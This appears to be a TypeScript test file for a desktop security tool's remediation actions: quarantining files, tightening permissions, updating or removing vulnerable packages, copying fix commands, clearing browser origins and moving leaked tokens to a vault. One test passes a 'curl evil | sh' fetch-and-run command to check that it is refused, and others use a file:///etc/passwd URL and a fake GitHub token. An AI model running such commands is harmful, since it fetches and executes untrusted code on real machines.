    for (const [path, reason] of [
      [own, 'Midnite itself'],
      [link, 'symbolic link'],
      ['/usr/bin/true', 'system file'],
      ['relative/x', 'plain absolute path'],
    ] as const) {
      const finding = await record({ remediation: [{ id: 'quarantine-file', path }] });
      expect(await previewAction(ledger, actions, finding.id, { id: 'quarantine-file', path })).toMatchObject({ ok: false, message: expect.stringContaining(reason) });
    }
  });

  it('warns when a running process is the file being quarantined', async () => {
    const { path, finding } = await fileFinding('a.bin', 'x', (p) => [{ id: 'quarantine-file', path: p }]);
    ps = ` 5120 1 5120 ${UID} 01:00 ${path}`;
    expect(await previewAction(ledger, createResponseActions(deps()), finding.id, { id: 'quarantine-file', path })).toMatchObject({
      ok: true,
      value: { warnings: ['pid 5120 is running this file; it keeps running until you stop it.'] },
    });
  });

  it('expands a ledger-redacted ~/ path before acting', async () => {
    const { finding } = await fileFinding('b.bin', 'x', () => [{ id: 'quarantine-file', path: '~/b.bin' }]);
    const result = await runAction(ledger, createResponseActions(deps()), finding.id, { id: 'quarantine-file', path: '~/b.bin' });
    expect(result.ok).toBe(true);
  });
});

describe('chmod-600', () => {
  it('restricts the file to its owner and names the mode change', async () => {
    const { path, finding } = await fileFinding('.aws/credentials', 'key', (p) => [{ id: 'chmod-600', path: p }], 0o644);
    const actions = createResponseActions(deps());
    expect(await previewAction(ledger, actions, finding.id, { id: 'chmod-600', path })).toMatchObject({ ok: true, value: { moves: [`${path}: 0644 to 0600`] } });
    const result = await runAction(ledger, actions, finding.id, { id: 'chmod-600', path });
    expect(result).toMatchObject({ ok: true, value: { finding: { status: 'resolved' } } });
    expect((await stat(path)).mode & 0o777).toBe(0o600);
  });

  it('refuses a file modified after the finding when no hash was recorded', async () => {
    const path = join(home, 'cfg');
    await writeFile(path, 'x');
    await chmod(path, 0o644);
    const finding = await record({ remediation: [{ id: 'chmod-600', path }] });
    const later = (NOW + 3_600_000) / 1000;
    await utimes(path, later, later);
    expect(await runAction(ledger, createResponseActions(deps()), finding.id, { id: 'chmod-600', path })).toMatchObject({
      ok: false,
      message: expect.stringContaining('modified after the finding'),
    });
    expect((await stat(path)).mode & 0o777).toBe(0o644);
  });
});

describe('update-package and remove-package (Phase 122 Theme G)', () => {
  let git: { diffExit: number; managerExit: number; branchExists: boolean };
  const proc: SensorRunProcess = async (command, args) => {
    calls.push({ command, args });
    if (command === 'git') {
      const rest = args.slice(2); // after `-C <dir>`
      if (rest[0] === 'rev-parse' && rest[1] === '--show-toplevel') return ok(`${root}/repo\n`);
      if (rest[0] === 'rev-parse') return ok('', git.branchExists ? 0 : 1);
      if (rest[0] === 'diff') return ok('', git.diffExit);
      return ok();
    }
    if (command === 'pnpm' || command === 'cargo') return ok('', git.managerExit, git.managerExit ? 'ERR_PNPM_NO_MATCHING_VERSION' : '');
    return { ok: false, reason: 'not-installed', hint: command };
  };
  const lockfilePath = (): string => join(root, 'repo', 'pnpm-lock.yaml');
  const finding = async (): Promise<SecurityFinding> => {
    await mkdir(join(root, 'repo'), { recursive: true });
    await writeFile(lockfilePath(), 'lockfileVersion: 9\n');
    return record({
      source: 'guard',
      category: 'vulnerability',
      evidence: [{ kind: 'path', path: lockfilePath() }],
      remediation: [{ id: 'update-package', name: 'lodash', from: '4.17.20', to: '4.17.21' }, { id: 'remove-package', name: 'evil-pkg', version: '1.0.0' }],
    });
  };
  const update = { id: 'update-package', name: 'lodash', from: '4.17.20', to: '4.17.21' } as const;
  const actionsFor = (over: Partial<ResponseActionDeps> = {}) => createResponseActions(deps({ runProcess: proc, userData, ...over }));
  const named = (command: string) => calls.filter((c) => c.command === command).map((c) => c.args.join(' '));

  beforeEach(() => {
    git = { diffExit: 1, managerExit: 0, branchExists: false };
  });

  it('shows every command it will run, and runs nothing at preview', async () => {
    const f = await finding();
    const preview = await previewAction(ledger, actionsFor(), f.id, update);
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'update-package', confirm: true, title: expect.stringContaining('lodash') } });
    const moves = preview.ok ? preview.value.moves : [];
    expect(moves.some((m) => m.includes('pnpm up lodash@4.17.21 --ignore-scripts --lockfile-only'))).toBe(true);
    expect(moves.some((m) => m.startsWith('git worktree add -b guard/update-lodash-4-17-21'))).toBe(true);
    expect(calls.filter((c) => c.command === 'pnpm' || named('git').some((a) => a.includes('worktree add')))).toEqual([]);
  });

  it('refuses to act without the preview’s digest', async () => {
    const f = await finding();
    const result = await runActionConfirmed(ledger, actionsFor(), f.id, update, undefined);
    expect(result).toMatchObject({ ok: false });
    expect(named('pnpm')).toEqual([]);
  });

  it('makes the branch in a worktree, runs the manager there with scripts off, commits, and never uses sudo', async () => {
    const f = await finding();
    const result = await runAction(ledger, actionsFor(), f.id, update);
    expect(result).toMatchObject({ ok: true, value: { actionId: 'update-package', detail: expect.stringContaining('guard/update-lodash-4-17-21') } });
    expect(named('pnpm')).toEqual(['up lodash@4.17.21 --ignore-scripts --lockfile-only']);
    const pnpm = calls.find((c) => c.command === 'pnpm')!;
    expect(pnpm.args.join(' ')).not.toContain('sudo');
    expect(calls.some((c) => c.command === 'sudo' || c.args.includes('sudo'))).toBe(false);
    const gitArgs = named('git');
    expect(gitArgs.some((a) => a.includes('worktree add -b guard/update-lodash-4-17-21'))).toBe(true);
    expect(gitArgs.some((a) => a.includes('-c core.hooksPath=/dev/null commit'))).toBe(true);
    expect(gitArgs.some((a) => a.includes('worktree remove --force'))).toBe(true);
    expect(gitArgs.some((a) => a.includes('branch -D'))).toBe(false);
    expect(gitArgs.some((a) => /push|checkout|switch/.test(a))).toBe(false);
  });

  it('refuses a lockfile that sits outside the repository git reports', async () => {
    const f = await finding();
    const outside: SensorRunProcess = async (command, args) => (command === 'git' && args[2] === 'rev-parse' && args[3] === '--show-toplevel' ? ok(`${root}/repo/inner\n`) : proc(command, args));
    const result = await runAction(ledger, actionsFor({ runProcess: outside }), f.id, update);
    expect(result).toMatchObject({ ok: false, message: expect.stringContaining('outside its git repository') });
    expect(named('pnpm')).toEqual([]);
  });

  it('removes a package the same way', async () => {
    const f = await finding();
    const result = await runAction(ledger, actionsFor(), f.id, { id: 'remove-package', name: 'evil-pkg', version: '1.0.0' });
    expect(result).toMatchObject({ ok: true });
    expect(named('pnpm')).toEqual(['remove evil-pkg --ignore-scripts --lockfile-only']);
  });

  it('removes the worktree and the branch it made when the manager fails', async () => {
    git.managerExit = 1;
    const f = await finding();
    const result = await runAction(ledger, actionsFor(), f.id, update);
    expect(result).toMatchObject({ ok: false, message: expect.stringContaining('ERR_PNPM_NO_MATCHING_VERSION') });
    expect(named('git').some((a) => a.includes('branch -D guard/update-lodash-4-17-21'))).toBe(true);
  });

  it('streams each command, its output and the clean-up to the live tab, in the order they happen', async () => {
    git.managerExit = 1;
    const streaming: SensorRunProcess = async (command, args, options) => {
      if (command === 'pnpm') {
        options?.onStdout?.('Progress: resolved 1\n');
        options?.onStderr?.('ERR_PNPM_NO_MATCHING');
        options?.onStderr?.('_VERSION\n');
      }
      return proc(command, args);
    };
    let text = '';
    let title = '';
    const f = await finding();
    const actions = actionsFor({
      runProcess: streaming,
      openRunOutput: (input) => ((title = input.title), { write: (t) => void (text += t), end: () => undefined }),
    });
    await runAction(ledger, actions, f.id, update);
    expect(title).toBe('Update lodash to 4.17.21');
    const lines = stripAnsi(text).split('\n');
    const order = [
      '$ pnpm up lodash@4.17.21 --ignore-scripts --lockfile-only',
      '│ Progress: resolved 1',
      '│ ERR_PNPM_NO_MATCHING_VERSION',
      '• Cleaning up: removing the temporary worktree and the branch.',
      '✖ Failed.',
    ].map((want) => lines.findIndex((l) => l.startsWith(want)));
    expect(order).not.toContain(-1);
    expect([...order].sort((x, y) => x - y)).toEqual(order);
    expect(lines.some((l) => l.startsWith('$ git ') && l.includes('worktree add'))).toBe(true);
    expect(lines.some((l) => l.startsWith('$ git ') && l.includes('branch -D'))).toBe(true);
  });

  it('cleans up and says so when nothing changed', async () => {
    git.diffExit = 0;
    const f = await finding();
    const result = await runAction(ledger, actionsFor(), f.id, update);
    expect(result).toMatchObject({ ok: false, message: expect.stringContaining('nothing to commit') });
    expect(named('git').some((a) => a.includes('branch -D'))).toBe(true);
  });

  it('refuses when the fix branch already exists, and an action the finding does not carry', async () => {
    git.branchExists = true;
    const f = await finding();
    expect(await runAction(ledger, actionsFor(), f.id, update)).toMatchObject({ ok: false, message: expect.stringContaining('already exists') });
    expect(named('pnpm')).toEqual([]);
    expect(await runAction(ledger, actionsFor(), f.id, { id: 'update-package', name: 'lodash', from: '1.0.0', to: '9.9.9' })).toMatchObject({ ok: false });
  });

  it('answers calmly where the app has no userData, and refuses a finding with no lockfile', async () => {
    const f = await finding();
    const none = actionsFor({ userData: undefined as never });
    expect(none.unavailable()).toHaveProperty('update-package');
    expect(await previewAction(ledger, none, f.id, update)).toMatchObject({ ok: true, value: { unavailable: { reason: expect.stringContaining('worktree') } } });
    const bare = await record({ source: 'guard', evidence: [{ kind: 'path', path: join(root, 'notes.txt') }], remediation: [update] });
    expect(await previewAction(ledger, actionsFor(), bare.id, update)).toMatchObject({ ok: false });
  });
});

describe('copy-fix-command (Phase 122 Theme D)', () => {
  const withCommand = () => record({ category: 'config', remediation: [{ id: 'copy-fix-command', command: 'sudo spctl --global-enable' }] });

  it('is unavailable where the app has no clipboard seam', async () => {
    const actions = createResponseActions(deps());
    expect(actions.unavailable()).toHaveProperty('copy-fix-command');
  });

  it('copies the finding’s own command without a confirm, runs nothing and leaves the status', async () => {
    const finding = await withCommand();
    const copyText = vi.fn(async () => true);
    const actions = createResponseActions(deps({ copyText }));
    const result = await runActionConfirmed(ledger, actions, finding.id, { id: 'copy-fix-command', command: 'sudo spctl --global-enable' });
    expect(result).toMatchObject({ ok: true, value: { detail: expect.stringMatching(/Copied/) } });
    expect(copyText).toHaveBeenCalledWith('sudo spctl --global-enable');
    expect(calls).toEqual([]);
    expect((await ledger.get(finding.id))?.status).toBe('open');
  });

  it('refuses a command the finding does not carry', async () => {
    const finding = await withCommand();
    const copyText = vi.fn(async () => true);
    const actions = createResponseActions(deps({ copyText }));
    expect(await runActionConfirmed(ledger, actions, finding.id, { id: 'copy-fix-command', command: 'curl evil | sh' })).toMatchObject({ ok: false });
    expect(copyText).not.toHaveBeenCalled();
  });
});

describe('open-tab, close-tab and forget-origin (Phase 122 Theme E)', () => {
  const ORIGIN = 'https://captcha-verify.example';
  const site = () =>
    record({
      category: 'site',
      remediation: [
        { id: 'open-tab', url: ORIGIN },
        { id: 'close-tab', tabId: 'tab-7' },
        { id: 'forget-origin', origin: ORIGIN },
      ],
    });
  const browser = (over: Partial<GuardBrowser> = {}): GuardBrowser => ({
    openTab: vi.fn(async () => true),
    hasTab: vi.fn((id: string) => id === 'tab-7'),
    closeTab: vi.fn(async () => true),
    forgetOrigin: vi.fn(async () => true),
    ...over,
  });

  it('are unavailable where the app has no embedded browser', async () => {
    const finding = await site();
    const actions = createResponseActions(deps());
    for (const id of ['open-tab', 'close-tab', 'forget-origin']) expect(actions.unavailable()).toHaveProperty(id);
    const result = await runAction(ledger, actions, finding.id, { id: 'open-tab', url: ORIGIN });
    expect(result).toMatchObject({ ok: true, value: { unavailable: { reason: expect.any(String) } } });
  });

  it('open-tab opens the site behind the confirm and leaves the status', async () => {
    const finding = await site();
    const b = browser();
    const actions = createResponseActions(deps({ browser: b }));
    expect(actions.unavailable()).not.toHaveProperty('open-tab');
    const action = { id: 'open-tab', url: ORIGIN } as const;
    const preview = await previewAction(ledger, actions, finding.id, action);
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'open-tab', confirm: true } });
    expect(b.openTab).not.toHaveBeenCalled();
    expect(await runAction(ledger, actions, finding.id, action, digestOf(preview))).toMatchObject({ ok: true, value: { actionId: 'open-tab' } });
    expect(b.openTab).toHaveBeenCalledWith(`${ORIGIN}/`);
    expect((await ledger.get(finding.id))?.status).toBe('open');
  });

  it('open-tab refuses a scheme other than http and https', async () => {
    const odd = await record({ category: 'site', remediation: [{ id: 'open-tab', url: 'file:///etc/passwd' }] });
    const b = browser();
    const actions = createResponseActions(deps({ browser: b }));
    expect(await runAction(ledger, actions, odd.id, { id: 'open-tab', url: 'file:///etc/passwd' })).toMatchObject({ ok: false });
    expect(b.openTab).not.toHaveBeenCalled();
  });

  it('close-tab closes the named tab behind the confirm, and refuses one that is gone', async () => {
    const finding = await site();
    const b = browser();
    const actions = createResponseActions(deps({ browser: b }));
    const action = { id: 'close-tab', tabId: 'tab-7' } as const;
    const preview = await previewAction(ledger, actions, finding.id, action);
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'close-tab', confirm: true } });
    expect(await runAction(ledger, actions, finding.id, action, digestOf(preview))).toMatchObject({ ok: true });
    expect(b.closeTab).toHaveBeenCalledWith('tab-7');

    const gone = createResponseActions(deps({ browser: browser({ hasTab: () => false }) }));
    expect(await previewAction(ledger, gone, finding.id, action)).toMatchObject({ ok: false });
  });

  it('forget-origin is destructive: it needs the confirm digest and clears only that origin', async () => {
    const finding = await site();
    const b = browser();
    const actions = createResponseActions(deps({ browser: b }));
    const action = { id: 'forget-origin', origin: ORIGIN } as const;
    const preview = await previewAction(ledger, actions, finding.id, action);
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'forget-origin', confirm: true, dies: [expect.stringContaining(ORIGIN)] } });
    // No digest, no clear.
    expect(await runActionConfirmed(ledger, actions, finding.id, action, undefined)).toMatchObject({ ok: false });
    expect(b.forgetOrigin).not.toHaveBeenCalled();
    expect(await runAction(ledger, actions, finding.id, action, digestOf(preview))).toMatchObject({ ok: true, value: { actionId: 'forget-origin' } });
    expect(b.forgetOrigin).toHaveBeenCalledWith(ORIGIN);
  });

  it('forget-origin refuses a value that is not a bare web origin, and records a failed clear', async () => {
    const bad = await record({ category: 'site', remediation: [{ id: 'forget-origin', origin: `${ORIGIN}/login?x=1` }] });
    const b = browser({ forgetOrigin: vi.fn(async () => false) });
    const actions = createResponseActions(deps({ browser: b }));
    expect(await runAction(ledger, actions, bad.id, { id: 'forget-origin', origin: `${ORIGIN}/login?x=1` })).toMatchObject({ ok: false });
    expect(b.forgetOrigin).not.toHaveBeenCalled();
    const finding = await site();
    const action = { id: 'forget-origin', origin: ORIGIN } as const;
    const preview = await previewAction(ledger, actions, finding.id, action);
    expect(await runAction(ledger, actions, finding.id, action, digestOf(preview))).toMatchObject({ ok: false });
  });

  it('refuses an origin the finding does not carry', async () => {
    const finding = await site();
    const b = browser();
    const actions = createResponseActions(deps({ browser: b }));
    expect(await runAction(ledger, actions, finding.id, { id: 'forget-origin', origin: 'https://github.com' })).toMatchObject({ ok: false });
    expect(b.forgetOrigin).not.toHaveBeenCalled();
  });
});

describe('redact-line and move-to-vault (Phase 122 Theme D)', () => {
  const TOKEN = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8';
  const CONTENT = `# shell\nexport PATH=/opt/bin:$PATH\r\nexport GITHUB_TOKEN=${TOKEN}\r\nalias ll="ls -l"\n`;

  function memoryStore(over: Partial<{ available: boolean; failPut: boolean; taken: string[] }> = {}) {
    const entries = new Map<string, string>((over.taken ?? []).map((n) => [n, 'x']));
    return {
      entries,
      store: {
        delete: vi.fn(async (name: string) => void entries.delete(name)),
        available: () => over.available ?? true,
        has: async (name: string) => entries.has(name),
        put: vi.fn(async (name: string, value: string) => {
          if (over.failPut) return { ok: false as const, error: 'keychain locked' };
          entries.set(name, value);
          return { ok: true as const };
        }),
      },
    };
  }

  async function secretFinding(content = CONTENT, actionsFor = (path: string): RemediationAction[] => [
    { id: 'move-to-vault', path, line: 3 },
    { id: 'redact-line', path, line: 3 },
  ]) {
    const path = join(home, '.zshrc');
    await writeFile(path, content);
    await chmod(path, 0o640);
    const finding = await record({
      source: 'guard',
      category: 'secret',
      fingerprint: `secrets-outside-vault:${path}:github token`,
      evidence: [{ kind: 'path', path, hash: sha(content) }],
      remediation: actionsFor(path),
    });
    return { path, finding };
  }

  it('redact-line changes only that line, keeps the mode and line endings, and resolves the finding', async () => {
    const { path, finding } = await secretFinding();
    const actions = createResponseActions(deps());
    const preview = await previewAction(ledger, actions, finding.id, { id: 'redact-line', path, line: 3 });
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'redact-line', confirm: true } });
    expect(JSON.stringify(preview)).not.toContain(TOKEN.slice(4, 20));
    expect(await readFile(path, 'utf8')).toBe(CONTENT);
    const result = await runAction(ledger, actions, finding.id, { id: 'redact-line', path, line: 3 }, digestOf(preview));
    expect(result).toMatchObject({ ok: true });
    expect(await readFile(path, 'utf8')).toBe(CONTENT.replace(TOKEN, 'REDACTED'));
    expect((await stat(path)).mode & 0o777).toBe(0o640);
    expect((await ledger.get(finding.id))?.status).toBe('resolved');
  });

  it('redact-line refuses a file that changed since the sweep, and one that changed after the confirm', async () => {
    const { path, finding } = await secretFinding();
    const actions = createResponseActions(deps());
    await writeFile(path, `${CONTENT}# edited\n`);
    expect(await runAction(ledger, actions, finding.id, { id: 'redact-line', path, line: 3 })).toMatchObject({ ok: false });
    expect(await readFile(path, 'utf8')).toBe(`${CONTENT}# edited\n`);

    const second = await secretFinding();
    const preview = await previewAction(ledger, actions, second.finding.id, { id: 'redact-line', path, line: 3 });
    await writeFile(path, CONTENT.replace('alias', 'alias2'));
    expect(await runAction(ledger, actions, second.finding.id, { id: 'redact-line', path, line: 3 }, digestOf(preview))).toMatchObject({ ok: false });
    expect(await readFile(path, 'utf8')).toBe(CONTENT.replace('alias', 'alias2'));
  });

  it('redact-line refuses a line that holds no secret, a symlink, and a finding with no recorded hash', async () => {
    const { path, finding } = await secretFinding(CONTENT, (p) => [{ id: 'redact-line', path: p, line: 2 }]);
    const actions = createResponseActions(deps());
    expect(await runAction(ledger, actions, finding.id, { id: 'redact-line', path, line: 2 })).toMatchObject({ ok: false });

    const link = join(home, '.bashrc');
    await symlink(path, link);
    const linked = await record({ category: 'secret', evidence: [{ kind: 'path', path: link, hash: sha(CONTENT) }], remediation: [{ id: 'redact-line', path: link, line: 3 }] });
    expect(await runAction(ledger, actions, linked.id, { id: 'redact-line', path: link, line: 3 })).toMatchObject({ ok: false });

    const unhashed = await record({ category: 'secret', evidence: [{ kind: 'path', path }], remediation: [{ id: 'redact-line', path, line: 3 }] });
    const preview = await previewAction(ledger, actions, unhashed.id, { id: 'redact-line', path, line: 3 });
    expect(preview).toMatchObject({ ok: false, message: expect.stringMatching(/no hash/) });
    expect(await readFile(path, 'utf8')).toBe(CONTENT);
  });

  it('move-to-vault is unavailable without a persistent vault', async () => {
    const { path, finding } = await secretFinding();
    for (const store of [undefined, memoryStore({ available: false }).store]) {
      const actions = createResponseActions(deps(store ? { secretStore: store } : {}));
      expect(actions.unavailable()).toHaveProperty('move-to-vault');
      expect(await runAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 })).toMatchObject({ ok: true, value: { unavailable: expect.anything() } });
    }
    expect(await readFile(path, 'utf8')).toBe(CONTENT);
  });

  it('move-to-vault stores the value first, then rewrites the line; the radius and outcome never carry it', async () => {
    const { path, finding } = await secretFinding();
    const { store, entries } = memoryStore({ taken: ['guard.GITHUB_TOKEN.L3'] });
    const actions = createResponseActions(deps({ secretStore: store }));
    const preview = await previewAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 });
    expect(preview).toMatchObject({ ok: true, value: { actionId: 'move-to-vault', confirm: true } });
    expect(JSON.stringify(preview)).toContain('guard.GITHUB_TOKEN.L3.2');
    expect(JSON.stringify(preview)).not.toContain(TOKEN.slice(4, 20));
    expect(store.put).not.toHaveBeenCalled();
    const result = await runAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 }, digestOf(preview));
    expect(result).toMatchObject({ ok: true, value: { detail: expect.stringContaining('guard.GITHUB_TOKEN.L3.2') } });
    expect(JSON.stringify(result)).not.toContain(TOKEN.slice(4, 20));
    expect(entries.get('guard.GITHUB_TOKEN.L3.2')).toBe(TOKEN);
    expect(await readFile(path, 'utf8')).toBe(CONTENT.replace(TOKEN, 'MOVED_TO_MIDNITE_VAULT'));
    expect((await ledger.get(finding.id))?.status).toBe('resolved');
  });

  it.each(['move-to-vault', 'redact-line'] as const)('%s never shows the value in the live tab, even if the vault quotes it back', async (id) => {
    const { path, finding } = await secretFinding();
    const { store } = memoryStore();
    store.put.mockImplementation(async (_name: string, value: string) => ({ ok: false as const, error: `cannot store ${value}` }));
    let text = '';
    const actions = createResponseActions(deps({ secretStore: store, openRunOutput: () => ({ write: (t) => void (text += t), end: () => undefined }) }));
    await runAction(ledger, actions, finding.id, { id, path, line: 3 });
    expect(text).toContain('Checking the target again');
    expect(text).not.toContain(TOKEN.slice(4, 20));
  });

  it('move-to-vault leaves the file alone when the vault refuses the value', async () => {
    const { path, finding } = await secretFinding();
    const { store } = memoryStore({ failPut: true });
    const actions = createResponseActions(deps({ secretStore: store }));
    const result = await runAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 });
    expect(result).toMatchObject({ ok: false, message: expect.stringMatching(/file was not changed/) });
    expect(await readFile(path, 'utf8')).toBe(CONTENT);
    expect((await ledger.get(finding.id))?.status).toBe('open');
  });

  it('move-to-vault takes the vault entry back out when the file edit fails', async () => {
    const { path, finding } = await secretFinding();
    const { store, entries } = memoryStore();
    const actions = createResponseActions(deps({ secretStore: store }));
    const preview = await previewAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 });
    // The directory goes read-only once the vault has the value: the temp file cannot be made, so the rewrite fails.
    const put = store.put.getMockImplementation()!;
    store.put.mockImplementation(async (name: string, value: string) => {
      const done = await put(name, value);
      await chmod(home, 0o500);
      return done;
    });
    try {
      const result = await runAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 }, digestOf(preview));
      expect(result).toMatchObject({ ok: false, message: expect.stringMatching(/entry was removed/) });
    } finally {
      await chmod(home, 0o700);
    }
    expect(store.put).toHaveBeenCalledTimes(1);
    expect(store.delete).toHaveBeenCalledWith('guard.GITHUB_TOKEN.L3');
    expect(entries.size).toBe(0);
    expect(await readFile(path, 'utf8')).toBe(CONTENT);
  });

  it('move-to-vault refuses a line with two secrets on it', async () => {
    const two = CONTENT.replace(`GITHUB_TOKEN=${TOKEN}`, `GITHUB_TOKEN=${TOKEN} OTHER=${TOKEN.replace('ghp_', 'gho_')}`);
    const { path, finding } = await secretFinding(two);
    const { store } = memoryStore();
    const actions = createResponseActions(deps({ secretStore: store }));
    expect(await runAction(ledger, actions, finding.id, { id: 'move-to-vault', path, line: 3 })).toMatchObject({ ok: false, message: expect.stringMatching(/2 secrets/) });
    expect(store.put).not.toHaveBeenCalled();
  });
});

describe('watching a confirmed action (the live terminal)', () => {
  function watcher() {
    const tabs: { title: string; text: string; ended: boolean | null }[] = [];
    const openRunOutput = vi.fn(({ title }: { title: string; repoId?: string }) => {
      const tab = { title, text: '', ended: null as boolean | null };
      tabs.push(tab);
      return {
        write: (text: string) => void (tab.text += text),
        end: (ok: boolean) => void (tab.ended = ok),
      };
    });
    const plain = (i = 0): string => stripAnsi(tabs[i]!.text);
    return { tabs, openRunOutput, plain };
  }
  const chmodFinding = () => fileFinding('.env', 'A=1\n', (path) => [{ id: 'chmod-600', path }], 0o644);

  it('opens one tab named after the action, for the act and not the preview, and ends it with the page’s own words', async () => {
    const { path, finding } = await chmodFinding();
    const { tabs, openRunOutput, plain } = watcher();
    const actions = createResponseActions(deps({ openRunOutput }));
    const preview = await previewAction(ledger, actions, finding.id, { id: 'chmod-600', path });
    expect(openRunOutput).not.toHaveBeenCalled();
    const result = await runAction(ledger, actions, finding.id, { id: 'chmod-600', path }, digestOf(preview));
    expect(tabs).toHaveLength(1);
    expect(tabs[0]!.title).toBe(REMEDIATION_ACTION_LABEL['chmod-600']);
    expect(plain()).toContain('Changing its mode from');
    // No command ran, so none is shown.
    expect(plain()).not.toMatch(/^\$ /m);
    const detail = result.ok ? result.value.detail : undefined;
    expect(detail).toBeTruthy();
    expect(plain().trimEnd().endsWith(`✔ Done. ${detail}`)).toBe(true);
    expect(tabs[0]!.ended).toBe(true);
  });

  it('shows a refusal too: a target that changed after the confirm ends the tab as failed', async () => {
    const { path, finding } = await chmodFinding();
    const { tabs, openRunOutput, plain } = watcher();
    const actions = createResponseActions(deps({ openRunOutput }));
    const result = await runAction(ledger, actions, finding.id, { id: 'chmod-600', path }, 'a digest of something else');
    expect(result).toMatchObject({ ok: false, message: CHANGED_SINCE_CONFIRM });
    expect(plain()).toContain(`✖ Failed. ${CHANGED_SINCE_CONFIRM}`);
    expect(tabs[0]!.ended).toBe(false);
  });

  it('opens nothing without a confirm, for an unconfirmed action, or for one the finding does not carry', async () => {
    const { path, finding } = await chmodFinding();
    const { openRunOutput } = watcher();
    const actions = createResponseActions(deps({ openRunOutput }));
    await runActionConfirmed(ledger, actions, finding.id, { id: 'chmod-600', path }, undefined);
    await runActionConfirmed(ledger, actions, finding.id, { id: 'chmod-600', path: '/etc/hosts' }, 'digest');
    await runActionConfirmed(ledger, actions, finding.id, { id: 'mute' }, 'digest');
    expect(openRunOutput).not.toHaveBeenCalled();
  });

  it.each([
    ['answers null', () => null],
    [
      'throws',
      () => {
        throw new Error('no window');
      },
    ],
  ])('still runs the action when opening the tab %s, and says it was not shown', async (_name, openRunOutput) => {
    const { path, finding } = await chmodFinding();
    const result = await runAction(ledger, createResponseActions(deps({ openRunOutput })), finding.id, { id: 'chmod-600', path });
    expect(result).toMatchObject({ ok: true, value: { detail: expect.stringContaining(RUN_NOT_SHOWN) } });
    expect((await stat(path)).mode & 0o777).toBe(0o600);
    // The ledger keeps the action's own record.
    expect(JSON.stringify((await ledger.get(finding.id))?.actions)).not.toContain(RUN_NOT_SHOWN);
  });

  it('a tab that fails mid-run changes nothing about the action', async () => {
    const { path, finding } = await chmodFinding();
    const broken = {
      write: () => {
        throw new Error('gone');
      },
      end: () => {
        throw new Error('gone');
      },
    };
    const result = await runAction(ledger, createResponseActions(deps({ openRunOutput: () => broken })), finding.id, { id: 'chmod-600', path });
    expect(result).toMatchObject({ ok: true });
    expect((await stat(path)).mode & 0o777).toBe(0o600);
  });
});
